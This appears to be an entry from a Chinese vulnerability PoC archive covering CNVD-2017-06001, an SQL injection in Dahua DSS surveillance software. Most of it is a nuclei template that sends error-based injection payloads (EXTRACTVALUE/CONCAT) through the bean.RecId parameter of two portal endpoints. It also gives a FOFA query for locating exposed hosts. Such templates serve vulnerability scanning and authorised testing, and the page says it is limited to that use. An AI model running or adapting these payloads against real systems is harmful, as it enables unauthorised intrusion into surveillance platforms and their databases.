---
title: 'CNVD-2017-06001: Dahua DSS - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: Dahua DSS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2017/CNVD-2017-06001.yaml
biupoc_url: https://poc.biu.life/ti/QeHrI8SQmSyp9Ke-5vvxvUKX14d3ehCQ20vRaybbvkQ6h8uRjJ86yqwCsJdTtwK2nHrmfVXPhVkGAtGv4Rl5LEpH
references:
- https://pentest-tools.com/vulnerabilities-exploits/dahua-dss-sql-injection-cnvd-2017-06001_25983
- https://github.com/projectdiscovery/nuclei-templates/issues/9423
- https://www.cnvd.org.cn/flaw/show/CNVD-2017-06001
- https://blog.csdn.net/qq_36618918/article/details/135123380
- https://avd.aliyun.com/detail?id=AVD-2021-910553
---

# CNVD-2017-06001: Dahua DSS - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QeHrI8SQmSyp9Ke-5vvxvUKX14d3ehCQ20vRaybbvkQ6h8uRjJ86yqwCsJdTtwK2nHrmfVXPhVkGAtGv4Rl5LEpH) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dahua DSS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: CNVD-2017-06001

info:
  name: Dahua DSS - SQL Injection
  author: napgh0st,ritikchaddha
  severity: high
  reference:
    - https://www.cnvd.org.cn/flaw/show/CNVD-2017-06001
  metadata:
    verified: true
    max-request: 2
    fofa-query: "app=\"dahua-DSS\""
  tags: cnvd,cnvd2017,sqli,dahua,vuln
variables:
  num: "999999999"

http:
  - method: GET
    path:
      - "{{BaseURL}}/portal/attachment_clearTempFile.action?bean.RecId=1') AND EXTRACTVALUE(534543,CONCAT(0x5c,md5({{num}}),0x5c)) AND ('n72Yk'='n72Yk&bean.TabName=1"
      - "{{BaseURL}}/portal/attachment_getAttList.action?bean.RecId=1') AND EXTRACTVALUE(534543,CONCAT(0x5c,md5({{num}}),0x5c)) AND ('n72Yk'='n72Yk&bean.TabName=1"

    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "XPATH syntax error:"
          - "c8c605999f3d8352d7bb792cf3fdb25"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502201cbad3efd3a310ebaaa7b7f2982245c3e51b4f6a984676f348150e745a354a55022100915c92eac10ccc4604a8e6f64460d5d2bdb18b036054d205eb044435bee55cae:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2017-06001-dahua-dss-sql-injection.yaml`](../../pocs/2025/2025_cnvd-2017-06001-dahua-dss-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2017/CNVD-2017-06001.yaml
- https://pentest-tools.com/vulnerabilities-exploits/dahua-dss-sql-injection-cnvd-2017-06001_25983
- https://github.com/projectdiscovery/nuclei-templates/issues/9423
- https://www.cnvd.org.cn/flaw/show/CNVD-2017-06001
- https://blog.csdn.net/qq_36618918/article/details/135123380
- https://avd.aliyun.com/detail?id=AVD-2021-910553
